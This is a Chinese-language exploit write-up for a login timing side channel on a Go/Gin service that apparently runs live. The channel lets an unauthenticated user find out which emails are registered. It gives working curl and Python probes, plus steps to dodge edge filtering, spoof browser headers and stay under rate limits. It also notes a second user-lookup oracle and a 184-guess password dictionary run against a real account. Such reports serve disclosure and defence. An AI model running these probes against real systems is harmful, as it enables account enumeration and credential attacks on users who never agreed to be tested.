# 登录接口时间侧信道 → 未认证邮箱存在性枚举（HCAI / Sub2API 系，Go + Gin）

## 一、结论

`POST /api/v1/auth/login`（JSON `{email,password}`）对**已注册邮箱**与**不存在邮箱**返回**逐字同形**的失败响应：

```
HTTP/1.1 401
Content-Length: 81
{"code":401,"message":"invalid email or password","reason":"INVALID_CREDENTIALS"}
```

status / Content-Length / body 三项全等，**任何单发请求都不可区分**。但两条分支的服务端工作量不同：

- 存在账号：用户记录命中 → **执行 bcrypt 口令比对**（慢路径，+0.39~0.56s）
- 不存在账号：用户查询阶段即返回（快路径）

⇒ 时延稳定二分，未认证者可用多次采样取中位判定任意邮箱是否为本实例注册用户。属统计型 oracle，需 ≥5 次采样/邮箱。

## 二、前置条件

1. **能直连源站 IP:443**。源站证书 CN 常与域名不匹配，须 `-k`；系统 DNS 优先返回 IPv6 时会直连 000，须 `curl -4` 或 `--resolve` 钉 IPv4。
2. **浏览器 UA + 站内 Origin/Referer**（默认 curl UA 可能被边缘层拦掉）。
3. **投递速率 ≥5.2s/发**：该端点按**真实出口 IP** 限速，实测约 13~14 次/70s 窗口；5.2s 间隔全程零 429。
4. **≥5 次采样取中位**。单发不可判别（本实例出现过 1.227s vs 1.312s 的擦边误判风险）。
5. **一个已知存在的账号作阳性基线**。若手上没有，先用同主体的**确定性** oracle 确认一个（示例：`GET /api/user-report?email=<邮箱>` → 200 + `user_id` = 存在 / 404 `{"error":"user not found"}` = 不存在），再把它作为 POS 回测时延。
6. 必须绕过系统/平台代理：`curl --noproxy '*'` 或 `requests.Session(trust_env=False)`。mitm 代理会复用连接、改写时序，把差分抹平（本类目标最常见的假阴性来源）。

## 三、复现步骤

### 0) 形态确认（3 发，缺一不可）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
HOST='mail.<主域>'
IP='<源站IP>'

# a) 缺 password → 400 / 137B，body 含 go-playground validator 文案：
#    Invalid request: Key: 'LoginRequest.Password' Error:Field validation for 'Password' failed on the 'required' tag
#    ⇒ 请求确实进入 Gin 应用层（不是网关统一伪造）
curl -sk -4 --noproxy '*' --resolve "$HOST:443:$IP" -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: https://$HOST" \
  -X POST "https://$HOST/api/v1/auth/login" --data '{"email":"a@b.c"}' \
  -w '\n%{http_code} %{size_download}\n'

# b) 空 JSON {} → 400 / 228B（Email 与 Password 两条 required 并列）

# c) 完整形状 + 任意错口令 → 401 / 81B 统一信封（下面 probe 即此形态）
```

### 1) 采样探针

```bash
probe(){  # $1=email
  curl -sk -4 --noproxy '*' --resolve "$HOST:443:$IP" \
    -A "$UA" -H 'Content-Type: application/json' \
    -H "Origin: https://$HOST" -H "Referer: https://$HOST/login" \
    -X POST "https://$HOST/api/v1/auth/login" \
    --data "{\"email\":\"$1\",\"password\":\"Zz9!notreal\"}" \
    -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n'
}

probe 'support@<主域>'                        # POS：已知存在
probe "zz-$(date +%s)-$$@example.com"         # NEG：随机不存在
```

**交替采样**（真→假→真→假），每组 n≥5（建议 8~12），每发之间 `sleep 5.2`，把 429 样本直接剔除（429 不是结论）。

```python
import socket, statistics, time, requests

HOST, IP = "mail.<主域>", "<源站IP>"
_orig = socket.getaddrinfo
socket.getaddrinfo = lambda h, *a, **k: _orig(IP, *a, **k) if h == HOST else _orig(h, *a, **k)

s = requests.Session(); s.trust_env = False          # 关键：关代理
s.headers.update({"User-Agent": "Mozilla/5.0 ... Chrome/131.0.0.0",
                  "Content-Type": "application/json",
                  "Origin": f"https://{HOST}", "Referer": f"https://{HOST}/login"})

def probe(email):
    t0 = time.perf_counter()
    r = s.post(f"https://{HOST}/api/v1/auth/login",
               json={"email": email, "password": "Zz9!notreal"},
               verify=False, timeout=40)
    return (time.perf_counter() - t0) * 1000, r.status_code, len(r.content)

POS, NEG = [], []
for _ in range(11):
    d, sc, n = probe("support@<主域>");            POS.append(d) if sc == 401 else None
    time.sleep(5.2)
    d, sc, n = probe("zz-%d@example.com" % time.time_ns()); NEG.append(d) if sc == 401 else None
    time.sleep(5.2)

print("POS n=%d med=%.3f min=%.3f max=%.3f" % (len(POS), statistics.median(POS), min(POS), max(POS)))
print("NEG n=%d med=%.3f min=%.3f max=%.3f" % (len(NEG), statistics.median(NEG), min(NEG), max(NEG)))
```

### 2) 判定

- **成立**：`median(POS) − median(NEG)` 稳定为正，且 **`min(POS) > max(NEG)`（两组零重叠）**。
- 单看中位差不够，必须看极值是否重叠；本实例 `min(POS)−max(NEG)=0.085s`。

本实例实测（n=11 POS / 13 NEG，交错顺序）：

| 组 | n | min | median | max |
|---|---|---|---|---|
| POS `support@<主域>` | 11 | 1.312 s | **1.336 s** | 1.611 s |
| NEG 随机不存在（三种域名） | 13 | 0.932 s | **0.949 s** | 1.227 s |

### 3) 三项必做对照（否则容易把假象当结论）

| 对照 | 做法 | 合格表现 |
|---|---|---|
| **反序** | 同一批把顺序颠倒为「先 NEG 后 POS」再测一轮 | 现象不变（排除排序/预热效应） |
| **换域** | NEG 分别用 `@<主域>` / `@outlook.com` / `@qq.com` | 三种域名都落快档 ⇒ 慢/快由**账号是否存在**驱动，不由域名驱动 |
| **独立 oracle 交叉** | 对同一批邮箱用同主体的确定性 oracle 复核 | 时延分组与存在性分组 100% 吻合（本实例 3/3 全对） |

### 4) 大样本印证（可选，成本高）

对真实账号连打 184 发：min 1.31 / med 1.33 / p90 1.44 / max 1.80，**<1.20s 的条数 = 0** ⇒ 184 vs 13 同样零重叠。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| 401 / 81B / `INVALID_CREDENTIALS`，两档逐字相同 | 响应层无差分，只能看时间 |
| `median(POS) − median(NEG)` ≥300ms 且 `min(POS) > max(NEG)` | 时间侧信道成立 |
| 两组分布重叠 / 差值 <300ms | 判据不成立：可能已加恒定延迟、改用恒定耗时哈希、或链路抖动过大 |
| 反序后现象消失 | 排序/预热假象，不是侧信道 |
| 换 NEG 域名 POS 时延跟着变 | 由域名/解析驱动，不是账号存在性 |
| 400 / 137B（validator 文案）与 401 / 81B 形态不同 | 请求已进应用层，401 是 handler 真实比对结果（不是网关伪造） |
| 429 | 被限速，样本作废，剔除而非分类 |

## 五、常见失败原因

1. **走了系统/平台代理**：连接复用 + mitm 改写时延，实测直接把差分抹平。必须 `--noproxy '*'` / `trust_env=False`。
2. **系统 DNS 返回 IPv6**：直连 000。加 `-4` 或 `--resolve <host>:443:<IPv4>`。
3. **默认 UA/无 Origin**：被边缘层 403 或挑战页拦掉，请求根本没到应用。
4. **间隔太密**：该端点按真实出口 IP 限速（约 13~14 次/70s），低于 5.2s 会 429；429 混进样本会污染中位数。
5. **采样太少**：只发 1~3 发会出现 1.227 vs 1.312 的擦边误判；必须 n≥5，最好交错。
6. **打错端点**：`/api/panel/login`、`/api/v1/auth/send-verify-code` 等都是不同实现，不能混用本判据。
7. **证书校验失败**：源站证书 CN 不匹配，不加 `-k` 直接 TLS 报错。

## 六、机理（推断，非直读）

存在账号在用户查询命中后走完 bcrypt 比对（+0.39~0.56s，与 bcrypt cost≈10–12 单次开销同量级）；不存在账号在用户查询阶段提前返回。旁证：口令长度拉到 200 字符或缩到 1 字符，POS 仍为 1.317 / 1.361 s ⇒ 耗时由「比对动作」而非「输入长度」决定。

## 七、影响边界（如实）

- 只泄露「该邮箱是否为本实例注册用户」；不返回口令、余额、角色、订单，未取得任何会话/JWT。
- 需 ≥5 发/邮箱，批量枚举成本高（5.2s/发 → 单邮箱约 1 分钟）。
- 若同主体另有确定性 oracle（一发即分三态），本条独立价值在于**不依赖旁路服务存活**、属生产登录接口自身缺陷。
- 未触达订单、兑换码、后台；对已知账号的 184 发字典全部 401，0 HIT。

## 八、证伪条件（任一成立即停手）

1. POS 与 NEG 分布重叠（出现某次 POS < 某次 NEG）⇒ 无侧信道；
2. 顺序颠倒后现象消失 ⇒ 排序/预热假象；
3. 换 NEG 域名后 POS 时延跟着变 ⇒ 域名驱动；
4. 独立 oracle 判定与时延分组矛盾 ⇒ 一方误判；
5. 大样本中存在真实账号 <1.20s 的样本 ⇒ 真实账号有时走快路径，判据失效。